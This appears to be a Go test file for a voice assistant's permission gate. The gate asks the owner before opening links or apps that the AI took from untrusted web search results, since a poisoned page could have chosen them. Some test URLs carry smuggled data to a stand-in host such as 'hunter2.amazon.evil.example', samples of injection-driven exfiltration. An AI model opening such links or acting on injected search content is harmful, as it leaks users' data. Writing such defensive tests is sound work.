package core_test

import (
	"encoding/json"
	"testing"

	"github.com/irobinson010/footman/internal/core"
	"github.com/irobinson010/footman/internal/llm"
	lfake "github.com/irobinson010/footman/internal/llm/fake"
	pfake "github.com/irobinson010/footman/internal/platform/fake"
)

// provRig is a pipeline whose memory already holds a web search's untrusted
// results (ADR-0052), so the next AI turn is tainted (ADR-0047). toml is the
// config the gate reads.
func provRig(t *testing.T, toml string) (*rig, *askRecorder) {
	t.Helper()
	conf := &askRecorder{answer: true}
	r, _ := memRig(t, core.DefaultContextTurns, func(d *core.Deps, _ *core.Config) { d.Gate = gateFor(t, toml, conf) })
	r.ai.SetCapabilities(searchCaps)
	r.p.SetWebSearch(true)
	r.ai.Queue(searchReply())
	r.submit(core.TriggerWake, "Footman, what are the best rated vacuums?")
	return r, conf
}

// ask has the AI make one tool call for utterance and then reply.
func (r *rig) ask(utterance, tool, args string) {
	r.t.Helper()
	r.ai.Queue(
		lfake.Reply{ToolCalls: []llm.ToolCall{{ID: "t1", Name: tool, Args: json.RawMessage(args)}}},
		lfake.Reply{Text: "Done."},
	)
	r.submit(core.TriggerWake, utterance)
}

// What the owner named in this turn opens at once, even though an earlier web
// search is in the conversation (ADR-0071).
func TestNamedOpenAfterSearchIsAuto(t *testing.T) {
	t.Run("site", func(t *testing.T) {
		r, conf := provRig(t, "")
		r.ask("Footman, could you open Amazon for me", "open_url", `{"url":"https://www.amazon.com"}`)
		if n := len(conf.requests()); n != 0 {
			t.Errorf("asked %d times for a site the owner named", n)
		}
		equal(t, "opened", r.launcher().URLs(), []string{"https://www.amazon.com"})
	})
	t.Run("app", func(t *testing.T) {
		r, conf := provRig(t, "")
		r.ask("Footman, could you open the Footman settings", "open_app", `{"app":"Footman"}`)
		if n := len(conf.requests()); n != 0 {
			t.Errorf("asked %d times for an app the owner named", n)
		}
		equal(t, "opened", r.launcher().Opened(), []pfake.Opened{{Kind: "app", Target: "Footman"}})
	})
	t.Run("several sites, all named", func(t *testing.T) {
		r, conf := provRig(t, "")
		r.ask("Footman, could you open Amazon and YouTube", "open_url", `{"urls":["https://www.amazon.com","https://www.youtube.com"]}`)
		if n := len(conf.requests()); n != 0 {
			t.Errorf("asked %d times", n)
		}
		equal(t, "opened", r.launcher().URLs(), []string{"https://www.amazon.com", "https://www.youtube.com"})
	})
}

// A target the owner did not name still asks: the AI took it from search
// results, and a poisoned page could have chosen it.
func TestUnnamedOpenAfterSearchStillAsks(t *testing.T) {
	for _, tc := range []struct {
		name, say, tool, args string
	}{
		{"a link from the results", "Footman, open the first link", "open_url", `{"url":"https://vacs.example/a"}`},
		{"a site other than the one named", "Footman, could you open Amazon", "open_url", `{"url":"https://shark.example"}`},
		{"one of several not named", "Footman, could you open Amazon and YouTube", "open_url", `{"urls":["https://www.amazon.com","https://shark.example"]}`},
		{"an app other than the one named", "Footman, could you open Amazon", "open_app", `{"app":"Terminal"}`},
		// The site is named but the link carries data the owner never said.
		{"query string with data", "Footman, could you open Amazon", "open_url", `{"url":"https://www.amazon.com/?q=hunter2"}`},
		{"path with data", "Footman, could you open Amazon", "open_url", `{"url":"https://www.amazon.com/hunter2"}`},
		{"data in the host", "Footman, could you open Amazon", "open_url", `{"url":"https://hunter2.amazon.evil.example"}`},
	} {
		t.Run(tc.name, func(t *testing.T) {
			r, conf := provRig(t, "")
			r.ask(tc.say, tc.tool, tc.args)
			if n := len(conf.requests()); n != 1 {
				t.Errorf("asked %d times, want 1", n)
			}
		})
	}
}

// permissions.trusted_opens turns the untrusted-content rule off for opening
// links and apps, but only those.
func TestTrustedOpensSetting(t *testing.T) {
	const on = "[permissions]\ntrusted_opens = true\n"
	t.Run("an unnamed link opens", func(t *testing.T) {
		r, conf := provRig(t, on)
		r.ask("Footman, open the first link", "open_url", `{"url":"https://vacs.example/a"}`)
		if n := len(conf.requests()); n != 0 {
			t.Errorf("asked %d times with trusted_opens on", n)
		}
		equal(t, "opened", r.launcher().URLs(), []string{"https://vacs.example/a"})
	})
	t.Run("an unnamed app starts", func(t *testing.T) {
		r, conf := provRig(t, on)
		r.ask("Footman, open that", "open_app", `{"app":"Terminal"}`)
		if n := len(conf.requests()); n != 0 {
			t.Errorf("asked %d times with trusted_opens on", n)
		}
	})
	t.Run("another act tool still asks", func(t *testing.T) {
		r, conf := provRig(t, on)
		r.ask("Footman, turn it down", "quick_action", `{"action":"mute"}`)
		if n := len(conf.requests()); n != 1 {
			t.Errorf("asked %d times, want 1", n)
		}
	})
}
